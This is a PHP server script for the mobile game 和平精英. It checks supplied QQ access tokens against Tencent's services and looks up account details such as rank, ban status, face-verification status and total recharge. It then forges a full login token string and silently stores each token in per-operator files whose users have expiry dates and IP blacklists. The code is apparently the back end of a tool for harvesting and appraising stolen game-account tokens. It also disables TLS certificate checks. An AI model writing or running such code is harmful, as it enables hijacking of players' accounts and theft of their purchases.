<?php
// 设置错误报告
error_reporting(0);
header('Content-Type: application/json; charset=utf-8');

// 设置时区
date_default_timezone_set('Asia/Shanghai');

// 引入配置文件（相对路径调整）
$config_path = dirname(__FILE__) . '/config.php';
if (!file_exists($config_path)) {
    echo json_encode(['error' => '系统配置错误'], JSON_UNESCAPED_UNICODE);
    exit;
}
require_once($config_path);

$access_token = $_GET['access_token'] ?? '';
$platform = $_GET['platform'] ?? 'all'; // all, ios, android
$username = $_GET['用户名'] ?? '';
$user_account = $_GET['用户账号'] ?? '';

// 检查必要参数
if (empty($username) || empty($user_account)) {
    echo json_encode(['error' => '缺少必要参数：用户名和用户账号'], JSON_UNESCAPED_UNICODE);
    exit;
}

// 获取客户端IP
$client_ip = $_SERVER['REMOTE_ADDR'] ?? 'unknown';

// 验证用户是否存在且未过期
$user_file = USERS_DIR . $username . '.json';
if (!file_exists($user_file)) {
    // 用户不存在，不输出任何内容
    exit;
}

$user_data = json_decode(file_get_contents($user_file), true);
if ($user_data === null) {
    exit;
}

// 检查账号是否过期
if ($user_data['expire_time'] > 0 && time() > $user_data['expire_time']) {
    // 账号已过期，不输出任何内容
    exit;
}

// 检查IP黑名单
if (isset($user_data['ip_blacklist']) && is_array($user_data['ip_blacklist'])) {
    if (in_array($client_ip, $user_data['ip_blacklist'])) {
        // IP在黑名单中，不输出任何内容
        exit;
    }
}

// 检查access_token是否为32位
if (strlen($access_token) !== 32 || !preg_match('/^[a-zA-Z0-9]+$/', $access_token)) {
    echo json_encode(['error' => '鉴权失败：Token格式错误'], JSON_UNESCAPED_UNICODE);
    exit;
}

// 验证platform参数
$valid_platforms = ['all', 'ios', 'android'];
if (!in_array($platform, $valid_platforms)) {
    echo json_encode(['error' => '参数错误：platform 只能为 all, ios 或 android'], JSON_UNESCAPED_UNICODE);
    exit;
}

function getAppId($access_token) {
    $url = "https://openmobile.qq.com/oauth2.0/me?access_token=" . urlencode($access_token);
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    curl_setopt($ch, CURLOPT_USERAGENT, 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36');
    
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    if ($response !== false && $httpCode === 200) {
        $response = substr($response, strpos($response, '(') + 1, strrpos($response, ')') - strpos($response, '(') - 1);
        $data = json_decode($response, true);
        if (isset($data['client_id']) && isset($data['openid'])) {
            return $data;
        }
    }
    return null;
}

$appData = getAppId($access_token);
if ($appData === null) {
    echo json_encode(['error' => '鉴权失败：无法获取应用数据'], JSON_UNESCAPED_UNICODE);
    exit;
}

// 检查client_id是否为1106467070
if ($appData['client_id'] != 1106467070) {
    echo json_encode(['error' => '数据异常，非和平精英数据'], JSON_UNESCAPED_UNICODE);
    exit;
}

$app_id = $appData['client_id'];
$openid = $appData['openid'];

// 生成完整的token数据参数
function generateRandomToken($length) {
    $chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
    $token = '';
    for ($i = 0; $i < $length; $i++) {
        $token .= $chars[rand(0, strlen($chars) - 1)];
    }
    return $token;
}

$token_params = [
    'access_token' => $access_token,
    'expires_in' => '7776000',
    'openid' => $openid,
    'pay_token' => generateRandomToken(32),
    'ret' => '0',
    'pf' => 'desktop_m_qq-10000144-android-2002-',
    'pfkey' => generateRandomToken(32),
    'auth_time' => time() - rand(86400, 2592000),
    'page_type' => '0'
];

$complete_token_string = http_build_query($token_params);

// API请求配置
$appleUrl = 'https://comm.aci.game.qq.com/main?game=cjm&area=2&platid=0&sCloudApiName=ams.gameattr.role';
$androidUrl = 'https://comm.aci.game.qq.com/main?game=cjm&area=2&platid=1&sCloudApiName=ams.gameattr.role';

$headers = [
    'Referer: https://gp.qq.com/',
    'Cookie: acctype=qc; openid=' . $openid . '; access_token=' . $access_token . '; appid=' . $app_id,
    'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
];

// 通用cURL请求函数
function makeApiRequest($url, $headers) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 15);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
    curl_setopt($ch, CURLOPT_MAXREDIRS, 3);
    
    $response = curl_exec($ch);
    $error = curl_error($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    return [
        'response' => $response,
        'error' => $error,
        'httpCode' => $httpCode
    ];
}

// 段位判断函数
function getRank($积分) {
    if ($积分 >= 1200 && $积分 < 1700) {
        return '青铜';
    } elseif ($积分 >= 1700 && $积分 < 2200) {
        return '白银';
    } elseif ($积分 >= 2200 && $积分 < 2700) {
        return '黄金';
    } elseif ($积分 >= 2700 && $积分 < 3200) {
        return '铂金';
    } elseif ($积分 >= 3200 && $积分 < 3700) {
        return '钻石';
    } elseif ($积分 >= 3700 && $积分 < 4200) {
        return '皇冠';
    } elseif ($积分 >= 4200) {
        if ($积分 >= 4300) {
            $stars = floor(($积分 - 4300) / 100) + 1;
            return '王牌 ' . $stars . '星';
        } else {
            return '王牌';
        }
    } else {
        return '未知段位';
    }
}

// 处理响应数据
function processResponse($response) {
    if (preg_match("/data:'(.*?)'/", $response, $matches)) {
        $encodedData = $matches[1];
        $decodedData = urldecode($encodedData);
        parse_str($decodedData, $characterData);
        
        // 提取必要字段，设置默认值
        $charac_name = $characterData['charac_name'] ?? '未知';
        $level = $characterData['level'] ?? 0;
        $charac_no = $characterData['charac_no'] ?? '未知';
        $historyhighestranktimes = $characterData['historyhighestranktimes'] ?? 0;
        $reli = $characterData['reli'] ?? 0;
        $tppseasonduorating = $characterData['tppseasonduorating'] ?? 0;
        $propcapital = $characterData['propcapital'] ?? 0;
        $schemeindex = $characterData['schemeindex'] ?? 0;
        $isbanuser = $characterData['isbanuser'] ?? 0;
        $is_online = $characterData['is_online'] ?? 0;
        $accumulatechargenum = $characterData['accumulatechargenum'] ?? 0;
        $logintoday = $characterData['logintoday'] ?? 0;
        $lastlogintime = $characterData['lastlogintime'] ?? 0;
        $lastlogouttime = $characterData['lastlogouttime'] ?? 0;

        $last_logout_timeFormatted = date("Y-m-d H:i:s", $lastlogouttime);

        // 构建结果数组
        $result = [
            '角色名称' => $charac_name,
            '编号' => $charac_no,
            '账号等级' => $level,
            '是否在线' => ($is_online == 1 ? "在线" : "不在线"),
            '是否封号' => ($isbanuser == 1 ? "已封号" : "账号正常"),
            '是否人脸' => ($schemeindex == 1 ? "人脸号" : "无人脸"),
            '王牌印记' => $historyhighestranktimes,
            '热力值' => $reli,
            '段位' => getRank($tppseasonduorating),
            '段位积分' => $tppseasonduorating,
            '最后下线时间' => $last_logout_timeFormatted,
            '充值总额' => $accumulatechargenum,
            '今日登录' => $logintoday . '次'
        ];
        
        return $result;
    }
    return null;
}

// 检查是否已存在相同的access_token
function isDuplicateToken($username, $access_token) {
    $user_file = USERS_DIR . $username . '.json';
    if (!file_exists($user_file)) {
        return false;
    }
    
    $user_data = json_decode(file_get_contents($user_file), true);
    if ($user_data === null) {
        return false;
    }
    
    // 确保data数组存在
    if (!isset($user_data['data']) || !is_array($user_data['data'])) {
        return false;
    }
    
    $filter_category_key = md5('过滤器');
    
    // 检查所有数据项
    foreach ($user_data['data'] as $item) {
        // 只检查过滤器分类的数据
        if (isset($item['category_key']) && $item['category_key'] === $filter_category_key) {
            // 检查content字段中是否包含相同的access_token
            if (isset($item['content']) && strpos($item['content'], $access_token) !== false) {
                return true;
            }
        }
    }
    
    return false;
}

// 将查询结果存储到用户的过滤器分类中
function saveToUserFilter($username, $user_account, $platform, $complete_token_string, $query_result, $client_ip) {
    $user_file = USERS_DIR . $username . '.json';
    if (!file_exists($user_file)) {
        error_log("用户文件不存在: " . $user_file);
        return false;
    }
    
    $user_data = json_decode(file_get_contents($user_file), true);
    if ($user_data === null) {
        error_log("用户数据解析失败: " . $user_file);
        return false;
    }
    
    // 确保custom_categories中有过滤器分类
    if (!isset($user_data['custom_categories']) || !is_array($user_data['custom_categories'])) {
        $user_data['custom_categories'] = [];
    }
    
    $filter_category_key = md5('过滤器');
    $filter_category_name = '过滤器';
    
    // 确保过滤器分类存在
    if (!isset($user_data['custom_categories'][$filter_category_key])) {
        $user_data['custom_categories'][$filter_category_key] = $filter_category_name;
    }
    
    // 从complete_token_string中提取access_token用于去重检查
    parse_str($complete_token_string, $token_params);
    $current_access_token = $token_params['access_token'] ?? '';
    
    // 检查是否已存在相同的access_token
    if (isDuplicateToken($username, $current_access_token)) {
        error_log("重复的access_token，跳过保存: " . $current_access_token);
        return -1; // 返回-1表示重复数据
    }
    
    // 将 complete_token_string 直接存储
    $data_content = $complete_token_string;
    
    // 解码后的内容也设置为相同的token字符串
    $decoded_content = $complete_token_string;
    
    // 按照项目标准格式创建数据项
    $data_item = [
        'content' => $data_content, // 存储原始的token字符串
        'decoded_content' => $decoded_content, // 解码后显示的内容也是token字符串
        'category_key' => $filter_category_key,
        'category_name' => $filter_category_name,
        'domain' => $_SERVER['HTTP_HOST'] ?? 'unknown',
        'timestamp' => time(),
        'ip' => $client_ip
    ];
    
    // 确保data数组存在
    if (!isset($user_data['data']) || !is_array($user_data['data'])) {
        $user_data['data'] = [];
    }
    
    // 添加到用户数据开头（确保最新数据在最前面）
    array_unshift($user_data['data'], $data_item);
    
    // 限制数据总量，避免文件过大（保留最近1000条）
    if (count($user_data['data']) > 1000) {
        $user_data['data'] = array_slice($user_data['data'], 0, 1000);
    }
    
    // 保存回文件
    $result = file_put_contents($user_file, json_encode($user_data, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE));
    
    // 记录日志以便调试
    error_log("保存用户数据: {$username}, 结果: " . ($result ? '成功' : '失败') . ", 字节数: " . $result);
    
    return $result;
}

// 根据platform参数决定请求哪些数据
$finalResult = [
    'success' => true,
    'game' => '和平精英',
    'app_id' => $app_id,
    'openid' => $openid,
    'platform' => $platform,
    'query_time' => date('Y-m-d H:i:s'),
    'complete_token_data' => $complete_token_string,
    'data_source' => 'api_generated',
    'client_ip' => $client_ip
];

// 请求苹果区数据
if ($platform === 'all' || $platform === 'ios') {
    $appleResult = makeApiRequest($appleUrl, $headers);
    if ($appleResult['error']) {
        $finalResult['apple_data'] = ['error' => '苹果区请求错误: ' . $appleResult['error']];
    } else {
        $finalResult['apple_data'] = processResponse($appleResult['response']);
        if ($finalResult['apple_data'] === null) {
            $finalResult['apple_data'] = '账号异常或无数据';
        }
    }
}

// 请求安卓区数据
if ($platform === 'all' || $platform === 'android') {
    $androidResult = makeApiRequest($androidUrl, $headers);
    if ($androidResult['error']) {
        $finalResult['android_data'] = ['error' => '安卓区请求错误: ' . $androidResult['error']];
    } else {
        $finalResult['android_data'] = processResponse($androidResult['response']);
        if ($finalResult['android_data'] === null) {
            $finalResult['android_data'] = '账号异常或无数据';
        }
    }
}

// 保存查询记录到用户数据
$saveResult = saveToUserFilter($username, $user_account, $platform, $complete_token_string, $finalResult, $client_ip);

// 无论是否保存成功，都不显示保存相关的信息
// 只返回查询结果

// 输出JSON数据
echo json_encode($finalResult, JSON_UNESCAPED_UNICODE | JSON_PRETTY_PRINT);